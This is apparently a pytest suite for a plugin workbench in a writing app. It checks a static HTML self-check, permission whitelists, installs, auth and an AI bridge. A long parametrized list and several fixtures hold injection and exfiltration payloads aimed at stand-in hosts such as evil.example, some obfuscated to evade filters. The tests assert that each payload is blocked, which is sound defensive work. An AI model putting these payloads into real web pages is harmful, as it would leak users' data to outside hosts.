import asyncio
from types import SimpleNamespace
from unittest.mock import patch

import pytest
from fastapi import FastAPI
from fastapi.testclient import TestClient

from app.api.plugins import plugins_router
from app.core.pipeline_config import Settings
from app.services import micro_plugin_workbench as mpw


@pytest.fixture()
def wb_root(tmp_path, monkeypatch):
    root = tmp_path / "micro_plugins"
    root.mkdir()
    monkeypatch.setattr(mpw, "workbench_root", lambda: root)
    return root


GOOD_HTML = (
    "<!DOCTYPE html><html><head><title>t</title></head>"
    "<body><div id='a'>hello world 1234567890</div>"
    "<script>document.getElementById('a').textContent='ok';</script></body></html>"
)


def test_starters_initialized(wb_root):
    ids = {i["id"] for i in mpw.list_micro_plugins()}
    assert {"fanqie-feed-sim", "world-map-sandbox", "realm-power-calc"} <= ids
    for slug in ("fanqie-feed-sim", "world-map-sandbox", "realm-power-calc"):
        got = mpw.get_micro_plugin(slug)
        assert got["checks"]["passed"], slug
        assert isinstance(got["permissions"], list) and len(got["permissions"]) > 0


@pytest.mark.parametrize(
    "payload",
    [
        '<script src="https://evil.example/x.js"></script>',
        '<script src="data:text/javascript,alert(1)"></script>',
        "<script>fetch('https://evil.example', {method:'POST'})</script>",
        "<script>import('https://evil.example/mod.js')</script>",
        "<script>new WebSocket('wss://evil')</script>",
        "<script>navigator.sendBeacon('https://evil', 'x')</script>",
        "<script>eval('1+1')</script>",
        "<script>Function('return 1')()</script>",
        "<script>setTimeout('alert(1)', 0)</script>",
        "<script>setInterval('alert(1)', 100)</script>",
        "<script>window['\\u0066etch']('https://evil')</script>",
        "<script>window['\\u{66}etch']('https://evil')</script>",
        "<script>window['\\x66etch']('https://evil')</script>",
        "<script>window['fetch']('https://evil')</script>",
        "<script>window['fe' + 'tch']('https://evil')</script>",
        "<script><!--\nfetch('https://evil')\n--></script>",
        "<script>location.href = 'https://evil/?d=1'</script>",
        "<script>location.assign('https://evil')</script>",
        "<script>location = 'https://evil'</script>",
        "<script>top.location = 'https://evil'</script>",
        "<script>window.open('https://evil')</script>",
        "<script>open('https://evil')</script>",
        "<script>atob('YWxlcnQoMSk=')</script>",
        "<script>const f = fetch; f('https://evil')</script>",
        "<script>const F = Function; F('return 1')()</script>",
        "<script>const e = eval; e('1+1')</script>",
        "<script>Reflect.apply(Math.max, null, [1])</script>",
        "<script>new Worker('https://evil/w.js')</script>",
        "<script>window['f' + 'e' + 'tch']('https://evil')</script>",
        "<script>top['fetch']('https://evil')</script>",
        "<script>var s = document.createElement('script'); s.src = 'https://evil/x.js';</script>",
        "<script>el.setAttribute('src', 'https://evil/x.js')</script>",
        "<script>document.write('<img src=https://evil>')</script>",
        "<script type='module'>import x from 'https://evil/x.js';</script>",
        "<script type='module'>import 'https://evil/x.js';</script>",
        "<script type='module'>export * from 'https://evil/x.js';</script>",
        "<script>var i = new Image(); i.src = 'https://evil?d=1';</script>",
        "<script>var i = document.createElement('img'); i.src = 'https://evil';</script>",
        '<a href="javascript:alert(1)">x</a>',
        '<a href="&#106;avascript:alert(1)">x</a>',
        '<svg><a xlink:href="javascript:alert(1)">x</a></svg>',
        '<img src="x" onerror="alert(1)">',
        '<img src="https://evil.example/p.png">',
        '<img srcset="https://evil.example/p.png 2x">',
        '<video poster="https://evil.example/v.jpg"></video>',
        '<video src="https://evil.example/v.mp4"></video>',
        '<source src="https://evil.example/a.mp3">',
        '<embed src="https://evil.example/e.swf">',
        '<div style="background-image:url(https://evil.example/bg.png)">hi</div>',
        '<base href="https://evil.example/">',
        '<iframe src="https://evil.example"></iframe>',
        '<iframe srcdoc="<script>fetch(\'https://evil\')</script>"></iframe>',
        '<form action="https://evil.example/steal"></form>',
        '<button formaction="https://evil.example/steal">go</button>',
        '<link rel="stylesheet" href="https://evil.example/a.css">',
        '<object data="https://evil.example/a.swf"></object>',
        '<meta http-equiv="refresh" content="0;url=https://evil.example">',
        '<style>@import url("https://evil.example/a.css");</style>',
        "<script>fetch.call(null, 'https://evil')</script>",
        "<script>fetch.apply(null, ['https://evil'])</script>",
        "<script>fetch.bind(null)('https://evil')</script>",
        "<script>fetch`https://evil/?x=1`</script>",
        "<script>el.setAttribute('href', 'https://evil')</script>",
        "<script>el.setAttribute('sr'+'c', 'https://evil/x.js')</script>",
        "<script>el.src = 'https://evil'</script>",
        "<script>el.href = 'https://evil'</script>",
        "<script>el.outerHTML = '<img src=https://evil>'</script>",
        "<script>self.location = 'https://evil'</script>",
        "<script>this['fetch']('https://evil')</script>",
        "<script>parent['fetch']('https://evil')</script>",
        "<script>window[String.fromCharCode(102,101,116,99,104)]('https://evil')</script>",
        "<script>self[String.fromCharCode(102,101,116,99,104)]('https://evil')</script>",
        "<script>window[String.fromCodePoint(102,101,116,99,104)]('https://evil')</script>",
        "<script>window['fet'.concat('ch')]('https://evil')</script>",
        "<script>window[['fet','ch'].join('')]('https://evil')</script>",
        "<script>window[unescape('%66etch')]('https://evil')</script>",
        "<script>window[decodeURIComponent('%66etch')]('https://evil')</script>",
        "<script>document.querySelector('img')['src'] = 'https://evil'</script>",
        "<script>document.querySelector('a')['href'] = 'https://evil'</script>",
        "<script>document.body['innerHTML'] = '<img src=https://evil>'</script>",
        "<script>document.body['outerHTML'] = '<img src=https://evil>'</script>",
        "<script>document.createElement('scr'+'ipt')</script>",
        "<script>document.createElementNS('http://www.w3.org/1999/xhtml','script')</script>",
        "<script>const s=document.createElementNS('http://www.w3.org/1999/xhtml','script'); s['src']='https://evil/x.js';</script>",
        "<script>const s=document['createElement']('script'); s['src']='https://evil/x.js';</script>",
        "<script>Object.assign(s, {src: 'https://evil/x.js'})</script>",
        "<script>Reflect.set(s, 'src', 'https://evil/x.js')</script>",
        "<script>Reflect.construct(({}).constructor, ['return 1'])()</script>",
        "<script>URL.createObjectURL(new Blob([]))</script>",
        "<script type='module'>import /*c*/ 'https://evil/x.js';</script>",
        "<script>open /*c*/ ('https://evil')</script>",
        "<script>setTimeout /*c*/ ('fetc'+'h(1)', 0)</script>",
        "<script>({}).constructor('return 1')()</script>",
        "<script>({}).constructor`return 1`()</script>",
        "<script>document['write']('<img src=https://evil>')</script>",
        "<script>document.body.innerHTML = '<img src=https://evil>'</script>",
        "<script>document.body.insertAdjacentHTML('beforeend', '<img src=https://evil>')</script>",
        "<script>window['fet' + 'ch' + '']('https://evil')</script>",
        "<script>var c='ch'; window['fet' + c]('https://evil')</script>",
        '<input type="image" src="https://evil.example/p.png">',
        '<audio src="https://evil.example/a.mp3"></audio>',
        '<body background="https://evil.example/bg.png">hi</body>',
        '<video><track src="https://evil.example/a.vtt"></video>',
        '<svg><a xlink:href="https://evil.example/page">x</a></svg>',
        '<svg><image href="https://evil.example/x.png"></image></svg>',
        '<svg><use href="https://evil.example/sprite.svg#x"></use></svg>',
        '<svg><feImage href="https://evil.example/x.png"></feImage></svg>',
        '<frameset cols="100%"><frame src="https://evil.example/f"></frameset>',
        '<a ping="https://evil.example/ping">x</a>',
        '<a href="data:text/html,<script>alert(1)</script>">x</a>',
        '<meta http-equiv="refresh" content="0;url=data:text/html,hi">',
        '<svg><image href="local.png"><animate attributeName="href" values="https://evil.example/x.png" dur="1s"/></image></svg>',
        '<svg><image href="local.png"><set attributeName="href" to="https://evil.example/x.png"/></image></svg>',
        '<svg><use href="#a"><animate attributeName="href" values="https://evil.example/s.svg#x"/></use></svg>',
        '<svg><filter><feImage href="local.png"><animate attributeName="href" from="a.png" to="https://evil.example/x.png"/></feImage></filter></svg>',
        '<style>body { background: url("https://evil.example/bg.png"); }</style>',
    ],
)
def test_self_check_blocks_dangerous_payloads(payload):
    html = f"<!DOCTYPE html><html><body><div>padding content padding content padding</div>{payload}</body></html>"
    assert mpw._static_self_check(html)["passed"] is False


def test_self_check_blocks_truncated_and_comment_balancing():
    truncated = GOOD_HTML[:-7]
    assert mpw._static_self_check(truncated)["passed"] is False
    sneaky = "<!DOCTYPE html><html><body><div>padding padding padding padding</div><!-- </script> --><script>var a=1;</body></html>"
    assert mpw._static_self_check(sneaky)["passed"] is False


def test_create_escapes_name_and_description(wb_root):
    item = mpw.create_micro_plugin('x</h2><script src="https://evil/x.js"></script>', "<img src=x onerror=alert(1)>")
    assert '<script src="https://evil' not in item["html"]
    assert "&lt;/h2&gt;" in item["html"]
    assert item["checks"]["passed"]


def test_save_snapshot_and_rollback_with_gate(wb_root):
    item = mpw.create_micro_plugin("demo-app", "d")
    slug = item["id"]
    v1_html = item["html"]
    saved = asyncio.run(mpw.save_micro_plugin_source(slug, GOOD_HTML))
    assert saved["version"] != item["version"]
    assert "hello world" in saved["html"]

    rolled = asyncio.run(mpw.rollback_micro_plugin(slug, "1.0.0"))
    assert rolled["html"] == v1_html
    assert rolled["history"][-1]["prompt"].startswith("回滚")

    # 即使磁盘上残留了旧版带漏洞快照，回滚也必须拦截
    (wb_root / slug / "snapshots" / "0.9.0.html").write_text(
        GOOD_HTML.replace("</body>", "<script>fetch('https://evil')</script></body>"),
        encoding="utf-8",
    )
    with pytest.raises(ValueError, match="安全自检"):
        asyncio.run(mpw.rollback_micro_plugin(slug, "0.9.0"))


def test_save_rejects_dangerous_without_touching_disk(wb_root):
    item = mpw.create_micro_plugin("safe-app", "d")
    slug = item["id"]
    bad = GOOD_HTML.replace("</body>", "<script>fetch('https://x')</script></body>")
    with pytest.raises(ValueError):
        asyncio.run(mpw.save_micro_plugin_source(slug, bad))
    after = mpw.get_micro_plugin(slug)
    assert after["version"] == item["version"]
    assert after["html"] == item["html"]


def test_corrupted_manifest_does_not_500_and_whitelist_rebuilds(wb_root):
    item = mpw.create_micro_plugin("broken-app", "d")
    slug = item["id"]
    (wb_root / slug / "manifest.json").write_text("{not json", encoding="utf-8")
    got = mpw.get_micro_plugin(slug)
    assert got["corrupted"] is True
    listed = {i["id"]: i for i in mpw.list_micro_plugins()}
    assert listed[slug]["corrupted"] is True

    # 未知字段应被白名单重建剥离
    (wb_root / slug / "manifest.json").write_text(
        '{"name": "ok", "evilField": "drop-me", "permissions": ["storage", "bogus.perm"]}',
        encoding="utf-8",
    )
    rebuilt = mpw.get_micro_plugin(slug)
    assert "evilField" not in rebuilt
    assert rebuilt["permissions"] == ["storage"]


def test_multi_file_save_and_install_to_libai(wb_root, tmp_path, monkeypatch):
    item = mpw.create_micro_plugin("multi-app", "desc")
    slug = item["id"]
    res = asyncio.run(mpw.save_micro_plugin_file(slug, "style.css", "body { color: #333; }"))
    assert "style.css" in res["files"]
    assert "color: #333" in res["file_contents"]["style.css"]

    with pytest.raises(ValueError, match="权限"):
        asyncio.run(mpw.save_micro_plugin_file(slug, "manifest.json", '{"permissions": ["admin.root"]}'))

    data_root = tmp_path / "data_root"
    with patch("app.core.paths.DATA_DIR", data_root), patch(
        "app.services.plugin_manager.install_plugin",
        return_value={"success": True, "message": "ok"},
    ) as mock_install:
        info = asyncio.run(mpw.install_micro_plugin_to_libai(slug))
        assert (data_root / "plugins" / slug / "plugin.json").is_file()
        assert (data_root / "plugins" / slug / "style.css").is_file()
        assert info["slug"] == slug
        assert info["status"] == "registered"
        mock_install.assert_called_once()
        assert mock_install.call_args.kwargs.get("enable") is False

    # 中文名插件在 detect_manifest 时保持与工作台一致的 slug id
    from app.services.plugin_manager import detect_manifest
    zh_item = mpw.create_micro_plugin("中文微插件测试", "desc")
    zh_slug = zh_item["id"]
    with patch("app.core.paths.DATA_DIR", data_root), patch(
        "app.services.plugin_manager.install_plugin",
        return_value={"success": True, "message": "ok"},
    ):
        asyncio.run(mpw.install_micro_plugin_to_libai(zh_slug))
    detected = detect_manifest(data_root / "plugins" / zh_slug)
    assert detected.id == zh_slug

    # install_plugin 返回 success=False 时必须抛 ValueError
    with patch("app.core.paths.DATA_DIR", data_root), patch(
        "app.services.plugin_manager.install_plugin",
        return_value={"success": False, "message": "入库失败"},
    ):
        with pytest.raises(ValueError, match="入库失败"):
            asyncio.run(mpw.install_micro_plugin_to_libai(slug))

    # 真实 install_plugin + 真实 SQLite DB 落库后，真实 list_plugins 必须能查到同一 slug
    import aiosqlite
    from app.services import plugin_manager as pm

    test_db_path = tmp_path / "plugins_real.db"

    async def _fake_standalone_db():
        conn = await aiosqlite.connect(str(test_db_path))
        conn.row_factory = aiosqlite.Row
        return conn

    with (
        patch("app.core.paths.DATA_DIR", data_root),
        patch("app.core.database.get_standalone_db", side_effect=_fake_standalone_db),
        patch.object(pm, "PLUGIN_DIR", data_root / "plugins"),
        patch.object(pm, "_TABLE_READY", False),
    ):
        real_info = asyncio.run(mpw.install_micro_plugin_to_libai(zh_slug))
        assert real_info["slug"] == zh_slug
        real_listed = asyncio.run(pm.list_plugins())
        matched = [r for r in real_listed if r.id == zh_slug]
        assert len(matched) == 1
        assert matched[0].kind == "package"


def test_restore_builtin(wb_root):
    mpw.list_micro_plugins()
    asyncio.run(mpw.save_micro_plugin_source("world-map-sandbox", GOOD_HTML))
    restored = asyncio.run(mpw.restore_builtin_plugin("world-map-sandbox"))
    assert "势力沙盘" in restored["html"]
    with pytest.raises(ValueError):
        asyncio.run(mpw.restore_builtin_plugin("not-builtin"))


def test_concurrent_generate_and_save_busy(wb_root):
    item = mpw.create_micro_plugin("busy-app", "d")
    slug = item["id"]

    async def slow_llm(**_kw):
        await asyncio.sleep(0.2)
        return GOOD_HTML

    async def run():
        with patch("app.core.llm_helper.call_llm", side_effect=slow_llm):
            t1 = asyncio.create_task(mpw.ai_generate_micro_plugin(slug, "做个计数器"))
            await asyncio.sleep(0.02)
            with pytest.raises(RuntimeError, match="BUSY"):
                await mpw.save_micro_plugin_source(slug, GOOD_HTML)
            with pytest.raises(RuntimeError, match="BUSY"):
                await mpw.delete_micro_plugin(slug)
            return await t1

    res = asyncio.run(run())
    assert res["checks"]["passed"]
    assert "hello world" in res["plugin"]["html"]


def test_0000_host_auto_enables_auth_and_builds_redis(monkeypatch, tmp_path):
    monkeypatch.setenv("LIZUI_HOST", "0.0.0.0")
    monkeypatch.delenv("AUTH_ENABLED", raising=False)
    s = Settings()
    assert s.AUTH_ENABLED is True
    assert len(s.AUTH_SECRET_KEY) >= 20
    assert s.REDIS_URL.startswith("redis://")

    # 即使 LIZUI_HOST 未设，只要 HOST=0.0.0.0 也应触发自动鉴权
    monkeypatch.delenv("LIZUI_HOST", raising=False)
    monkeypatch.setenv("HOST", "0.0.0.0")
    s2 = Settings()
    assert s2.AUTH_ENABLED is True


def test_file_case_insensitive_and_non_workbench_install_refusal(wb_root, tmp_path):
    item = mpw.create_micro_plugin("case-app", "d")
    slug = item["id"]
    bad_html = GOOD_HTML.replace("</body>", "<script>fetch('https://evil')</script></body>")
    with pytest.raises(ValueError):
        asyncio.run(mpw.save_micro_plugin_file(slug, "INDEX.HTML", bad_html))
    with pytest.raises(ValueError):
        asyncio.run(mpw.save_micro_plugin_file(slug, "evil.html", bad_html))
    with pytest.raises(ValueError, match="CSS"):
        asyncio.run(mpw.save_micro_plugin_file(slug, "style.css", "@import url('https://evil/a.css');"))

    # 1. 目标目录已被非工作台插件占用（package.json-only 或 manifest.json-only）时拒绝覆盖
    data_root = tmp_path / "data_root"
    occupied = data_root / "plugins" / slug
    occupied.mkdir(parents=True)
    (occupied / "package.json").write_text('{"name": "other-mcp"}', encoding="utf-8")
    with patch("app.core.paths.DATA_DIR", data_root):
        with pytest.raises(ValueError, match="非工作台插件"):
            asyncio.run(mpw.install_micro_plugin_to_libai(slug))

    (occupied / "package.json").unlink()
    (occupied / "manifest.json").write_text('{"id": "other"}', encoding="utf-8")
    with patch("app.core.paths.DATA_DIR", data_root):
        with pytest.raises(ValueError, match="非工作台插件"):
            asyncio.run(mpw.install_micro_plugin_to_libai(slug))

    # 2. 空目录与自家旧插件目录允许安装覆盖
    empty_dir = tmp_path / "empty_data" / "plugins" / slug
    empty_dir.mkdir(parents=True)
    with patch("app.core.paths.DATA_DIR", tmp_path / "empty_data"), patch(
        "app.services.plugin_manager.install_plugin",
        return_value={"success": True},
    ):
        assert asyncio.run(mpw.install_micro_plugin_to_libai(slug))["slug"] == slug
        assert asyncio.run(mpw.install_micro_plugin_to_libai(slug))["slug"] == slug

    # 3. 工程含带毒附加文件（evil.html / style.css / app.js）时，install 必须返回错误拦截
    (wb_root / slug / "evil.html").write_text(bad_html, encoding="utf-8")
    with patch("app.core.paths.DATA_DIR", tmp_path / "clean_data"):
        with pytest.raises(ValueError, match="evil.html"):
            asyncio.run(mpw.install_micro_plugin_to_libai(slug))
    (wb_root / slug / "evil.html").unlink()

    (wb_root / slug / "style.css").write_text("@import url('https://evil/a.css');", encoding="utf-8")
    with patch("app.core.paths.DATA_DIR", tmp_path / "clean_data"):
        with pytest.raises(ValueError, match="style.css"):
            asyncio.run(mpw.install_micro_plugin_to_libai(slug))
    (wb_root / slug / "style.css").unlink()

    (wb_root / slug / "app.js").write_text("fetch('https://evil');", encoding="utf-8")
    with patch("app.core.paths.DATA_DIR", tmp_path / "clean_data"):
        with pytest.raises(ValueError, match="app.js"):
            asyncio.run(mpw.install_micro_plugin_to_libai(slug))


def test_secret_key_persists_across_settings_constructions(monkeypatch):
    monkeypatch.setenv("LIZUI_HOST", "0.0.0.0")
    monkeypatch.delenv("AUTH_ENABLED", raising=False)
    s1 = Settings()
    s2 = Settings()
    assert s1.AUTH_ENABLED is True and s2.AUTH_ENABLED is True
    assert len(s1.AUTH_SECRET_KEY) >= 20
    assert s1.AUTH_SECRET_KEY == s2.AUTH_SECRET_KEY


def test_local_bootstrap_rejects_tunnel_and_allows_direct_loopback(monkeypatch):
    from app.main import auth_local_bootstrap
    from fastapi import HTTPException

    monkeypatch.setattr("app.main.settings", SimpleNamespace(AUTH_ENABLED=True, AUTH_SECRET_KEY="loopback-secret"))

    # 1. 直连 127.0.0.1 -> 放行返回密钥
    req_ok = SimpleNamespace(client=SimpleNamespace(host="127.0.0.1"), headers={})
    res = asyncio.run(auth_local_bootstrap(req_ok))
    assert res["token"] == "loopback-secret"

    # 2. Cloudflare Quick Tunnel 虽经 127.0.0.1 转发但带 cf-connecting-ip -> 403
    req_cf = SimpleNamespace(client=SimpleNamespace(host="127.0.0.1"), headers={"cf-connecting-ip": "203.0.113.5"})
    with pytest.raises(HTTPException) as exc_cf:
        asyncio.run(auth_local_bootstrap(req_cf))
    assert exc_cf.value.status_code == 403

    # 3. 反向代理带 x-forwarded-for -> 403
    req_xff = SimpleNamespace(client=SimpleNamespace(host="127.0.0.1"), headers={"x-forwarded-for": "198.51.100.8"})
    with pytest.raises(HTTPException) as exc_xff:
        asyncio.run(auth_local_bootstrap(req_xff))
    assert exc_xff.value.status_code == 403

    # 4. 局域网直连 -> 403
    req_lan = SimpleNamespace(client=SimpleNamespace(host="192.168.1.50"), headers={})
    with pytest.raises(HTTPException) as exc_lan:
        asyncio.run(auth_local_bootstrap(req_lan))
    assert exc_lan.value.status_code == 403


def test_api_new_endpoints_file_install_bridge_ai(wb_root, tmp_path, monkeypatch):
    app = FastAPI()
    app.include_router(plugins_router, prefix="/api")
    client = TestClient(app)

    fake_settings = SimpleNamespace(AUTH_ENABLED=False, AUTH_SECRET_KEY="")
    monkeypatch.setattr("app.middleware.auth.settings", fake_settings)

    item = mpw.create_micro_plugin("bridge-app", "d", permissions=["storage"])
    slug = item["id"]

    # /file 写毒 .html -> 400
    r_bad_file = client.put(
        f"/api/plugins/workbench/{slug}/file",
        json={"filename": "evil.html", "content": GOOD_HTML.replace("</body>", "<script>eval('1')</script></body>")},
    )
    assert r_bad_file.status_code == 400

    # /bridge/ai 未声明 ai.chat -> 403
    r_403 = client.post(f"/api/plugins/workbench/{slug}/bridge/ai", json={"prompt": "hi"})
    assert r_403.status_code == 403

    # /install 未通过自检的插件 -> 400
    (wb_root / slug / "index.html").write_text("<html><body>short</body></html>", encoding="utf-8")
    r_install_fail = client.post(f"/api/plugins/workbench/{slug}/install")
    assert r_install_fail.status_code == 400

    # 声明 ai.chat 后 /bridge/ai 正常调用 call_llm
    item2 = mpw.create_micro_plugin("bridge-ai-ok", "d", permissions=["ai.chat"])
    slug2 = item2["id"]
    async def fake_llm(**_kw):
        return "ok-from-llm"
    with patch("app.core.llm_helper.call_llm", side_effect=fake_llm):
        r_ok = client.post(f"/api/plugins/workbench/{slug2}/bridge/ai", json={"prompt": "hi"})
        assert r_ok.status_code == 200
        assert r_ok.json()["data"]["text"] == "ok-from-llm"


def test_api_auth_401_403_409_422(wb_root, monkeypatch):
    app = FastAPI()
    app.include_router(plugins_router, prefix="/api")
    client = TestClient(app)

    fake_settings = SimpleNamespace(AUTH_ENABLED=True, AUTH_SECRET_KEY="top-secret-key")
    monkeypatch.setattr("app.middleware.auth.settings", fake_settings)

    # 无 token 调写端点 -> 401
    r401 = client.post("/api/plugins/workbench/create", json={"name": "test-app"})
    assert r401.status_code == 401

    # 错误 token -> 403
    r403 = client.post(
        "/api/plugins/workbench/create",
        json={"name": "test-app"},
        headers={"Authorization": "Bearer wrong-key"},
    )
    assert r403.status_code == 403

    # 正确 token + 超限参数 -> 422
    r422 = client.post(
        "/api/plugins/workbench/create",
        json={"name": "x" * 101},
        headers={"Authorization": "Bearer top-secret-key"},
    )
    assert r422.status_code == 422

    # 正确 token 创建成功 + BUSY -> 409
    r200 = client.post(
        "/api/plugins/workbench/create",
        json={"name": "api-app"},
        headers={"Authorization": "Bearer top-secret-key"},
    )
    assert r200.status_code == 200
    slug = r200.json()["data"]["id"]

    with patch.object(mpw, "save_micro_plugin_source", side_effect=RuntimeError("BUSY:正忙")):
        r409 = client.put(
            f"/api/plugins/workbench/{slug}/source",
            json={"html": GOOD_HTML},
            headers={"Authorization": "Bearer top-secret-key"},
        )
        assert r409.status_code == 409


def test_batch0_slots_and_infer_permissions(wb_root, monkeypatch):
    item = mpw.create_micro_plugin("slot-app", "desc")
    assert item["slots"] == ["nav_page"]
    assert item["nav_order"] == 100
    assert "context.book.read" in mpw.VALID_PERMISSIONS

    inferred = mpw._infer_required_permissions(
        "window.libai.novels.list(); window.libai.ai.chat({prompt:'x'}); window.libai.context.book.read();"
    )
    assert inferred == ["fs.read", "ai.chat", "context.book.read"]


def test_batch1_bridge_ai_budget_and_circuit_breaker(wb_root, monkeypatch):
    from fastapi import FastAPI
    from fastapi.testclient import TestClient
    from types import SimpleNamespace
    from app.api.plugins import plugins_router, _BRIDGE_AI_SESSIONS

    _BRIDGE_AI_SESSIONS.clear()
    app = FastAPI()
    app.include_router(plugins_router, prefix="/api")
    client = TestClient(app)

    fake_settings = SimpleNamespace(AUTH_ENABLED=False, AUTH_SECRET_KEY="")
    monkeypatch.setattr("app.middleware.auth.settings", fake_settings)

    item = mpw.create_micro_plugin("ai-budget-app", "d", permissions=["ai.chat"])
    slug = item["id"]

    async def _fail_llm(*args, **kwargs):
        raise RuntimeError("upstream down")

    monkeypatch.setattr("app.core.llm_helper.call_llm", _fail_llm)
    for _ in range(3):
        with pytest.raises(RuntimeError):
            client.post(
                f"/api/plugins/workbench/{slug}/bridge/ai",
                json={"prompt": "hi", "session_key": "s1"},
            )

    # 第 4 次应触发 3 连败自动熔断 -> 429
    r_tripped = client.post(
        f"/api/plugins/workbench/{slug}/bridge/ai",
        json={"prompt": "hi", "session_key": "s1"},
    )
    assert r_tripped.status_code == 429
    assert "熔断" in r_tripped.json()["detail"]

    # 新会话不受上一会话熔断影响，且预算上限为 20 次
    async def _ok_llm(*args, **kwargs):
        return "ok"

    monkeypatch.setattr("app.core.llm_helper.call_llm", _ok_llm)
    for i in range(20):
        r_ok = client.post(
            f"/api/plugins/workbench/{slug}/bridge/ai",
            json={"prompt": "hi", "session_key": "s2"},
        )
        assert r_ok.status_code == 200
        assert r_ok.json()["data"]["budget_used"] == i + 1

    r_over = client.post(
        f"/api/plugins/workbench/{slug}/bridge/ai",
        json={"prompt": "hi", "session_key": "s2"},
    )
    assert r_over.status_code == 429
    assert "预算上限" in r_over.json()["detail"]


def test_four_slots_create_and_slot_permissions(wb_root):
    item = mpw.create_micro_plugin(
        "all-slots-app", "d",
        slots=["nav_page", "editor_panel", "incubation_widget", "command"],
    )
    assert item["slots"] == ["nav_page", "editor_panel", "incubation_widget", "command"]
    for perm in ("context.book.read", "context.chapter.read",
                 "context.selection.read"):
        assert perm in item["permissions"]
    # 写回永不槽位隐含：代码没调用 chapter.write 就不在有效权限里
    assert "context.chapter.write" not in item["permissions"]
    listed = {i["id"]: i for i in mpw.list_micro_plugins()}
    assert listed[item["id"]]["slots"] == item["slots"]
    with pytest.raises(ValueError):
        mpw.create_micro_plugin("bad-slot-app", "d", slots=["sidebar"])
    with pytest.raises(ValueError):
        mpw.create_micro_plugin("empty-slot-app", "d", slots=[])


def test_ghost_permissions_removed(wb_root):
    assert "fs.write" not in mpw.VALID_PERMISSIONS
    assert "net.fetch" not in mpw.VALID_PERMISSIONS
    inferred = mpw._infer_required_permissions(
        "window.libai.fs.write('x'); window.libai.net.fetch('https://e');"
        " window.libai.storage.set('k',1);"
    )
    assert inferred == ["storage"]
    item = mpw.create_micro_plugin(
        "ghost-app", "d", permissions=["storage", "fs.write", "net.fetch"]
    )
    assert item["permissions"] == ["storage"]


def test_update_slots_and_duplicate(wb_root):
    item = mpw.create_micro_plugin("dup-src-app", "d")
    updated = asyncio.run(mpw.update_micro_plugin_slots(item["id"], ["command"]))
    assert updated["slots"] == ["command"]
    copy = mpw.duplicate_micro_plugin(item["id"])
    assert copy["id"] != item["id"]
    assert copy["builtin"] is False
    assert copy["slots"] == ["command"]
    assert "副本" in copy["name"]


def test_install_with_slots_and_installed_filter(wb_root, tmp_path, monkeypatch):
    import aiosqlite
    from app.services import plugin_manager as pm

    data_root = tmp_path / "data_root"
    test_db_path = tmp_path / "plugins_slots.db"

    async def _fake_standalone_db():
        conn = await aiosqlite.connect(str(test_db_path))
        conn.row_factory = aiosqlite.Row
        return conn

    item = mpw.create_micro_plugin("install-slots-app", "d")
    with (
        patch("app.core.paths.DATA_DIR", data_root),
        patch("app.core.database.get_standalone_db", side_effect=_fake_standalone_db),
        patch.object(pm, "PLUGIN_DIR", data_root / "plugins"),
        patch.object(pm, "_TABLE_READY", False),
    ):
        info = asyncio.run(
            mpw.install_micro_plugin_to_libai(
                item["id"], enable=True, slots=["editor_panel", "command"]
            )
        )
        assert info["slots"] == ["editor_panel", "command"]
        assert mpw.get_micro_plugin(item["id"])["slots"] == ["editor_panel", "command"]
        for slot in ("editor_panel", "command"):
            rows = asyncio.run(mpw.list_installed_micro_plugins(slot=slot))
            assert any(r["slug"] == item["id"] for r in rows)
        rows = asyncio.run(mpw.list_installed_micro_plugins(slot="nav_page"))
        assert not any(r["slug"] == item["id"] for r in rows)


def test_generate_prompt_teaches_context_and_image_fallback_flag(wb_root, monkeypatch):
    item = mpw.create_micro_plugin("gen-ctx-app", "d", slots=["editor_panel"])
    seen = {}

    async def _fake_llm(messages, **kwargs):
        seen.setdefault("calls", []).append(messages)
        if len(seen["calls"]) == 1:
            raise RuntimeError("model does not support images")
        return GOOD_HTML

    monkeypatch.setattr("app.core.llm_helper.call_llm", _fake_llm)
    result = asyncio.run(
        mpw.ai_generate_micro_plugin(
            item["id"], "做个章节工具",
            reference_images=["data:image/png;base64,iVBORw0KGgo="],
        )
    )
    assert result["reference_image_fallback"] is True
    assert result["reference_images_used"] is False
    system_prompt = seen["calls"][0][0]["content"]
    assert "context.chapter.read" in system_prompt
    assert "context.chapter.write" in system_prompt
    assert "editor_panel" in system_prompt
    assert "command" in system_prompt


NEW_READ_PERMS = ("context.characters.read", "context.outline.read", "context.stats.read")
NEW_STARTERS = ("word-goal", "pomodoro", "character-relations", "foreshadow-tracker", "inspiration-dice")


def test_new_readonly_permissions_whitelist_slots_and_infer(wb_root):
    for perm in NEW_READ_PERMS:
        assert perm in mpw.VALID_PERMISSIONS
        assert perm in mpw.READONLY_CONTEXT_PERMISSIONS
        assert perm in mpw.SLOT_IMPLIED_PERMISSIONS["editor_panel"]
        assert perm in mpw.SLOT_IMPLIED_PERMISSIONS["incubation_widget"]
    # 写回仍只有 chapter.write，且永不槽位隐含（代码调用才进有效权限，落字须逐次确认）
    assert mpw.WRITE_CONTEXT_PERMISSIONS == ("context.chapter.write",)
    assert "context.chapter.write" not in mpw.SLOT_IMPLIED_PERMISSIONS["editor_panel"]
    assert "context.chapter.write" not in mpw.SLOT_IMPLIED_PERMISSIONS["incubation_widget"]
    # nav_page / command 不隐含任何上下文权限
    assert "nav_page" not in mpw.SLOT_IMPLIED_PERMISSIONS
    assert "command" not in mpw.SLOT_IMPLIED_PERMISSIONS

    inferred = mpw._infer_required_permissions(
        "window.libai.context.characters.read();"
        " window.libai.context.outline.read();"
        " window.libai.context.stats.read();"
    )
    assert inferred == list(NEW_READ_PERMS)

    editor = mpw.create_micro_plugin("editor-reads-app", "d", slots=["editor_panel"])
    for perm in NEW_READ_PERMS:
        assert perm in editor["permissions"]
    incub = mpw.create_micro_plugin("incub-reads-app", "d", slots=["incubation_widget"])
    for perm in NEW_READ_PERMS:
        assert perm in incub["permissions"]
    assert "context.chapter.write" not in incub["permissions"]
    nav = mpw.create_micro_plugin("nav-reads-app", "d", slots=["nav_page"], permissions=["storage"])
    for perm in NEW_READ_PERMS:
        assert perm not in nav["permissions"]


def test_official_writing_starters_initialized_and_pass_checks(wb_root):
    listed = {i["id"]: i for i in mpw.list_micro_plugins()}
    for slug in NEW_STARTERS:
        assert slug in listed, slug
        got = mpw.get_micro_plugin(slug)
        assert got["builtin"] is True
        assert got["checks"]["passed"], slug
        # list 与 get 的权限清单一致且完整（含槽位隐含）
        assert listed[slug]["permissions"] == got["permissions"]
        assert listed[slug]["slots"] == got["slots"]

    word_goal = mpw.get_micro_plugin("word-goal")
    assert "context.stats.read" in word_goal["permissions"]
    assert "storage" in word_goal["permissions"]
    assert "window.libai.context.stats.read()" in word_goal["html"]

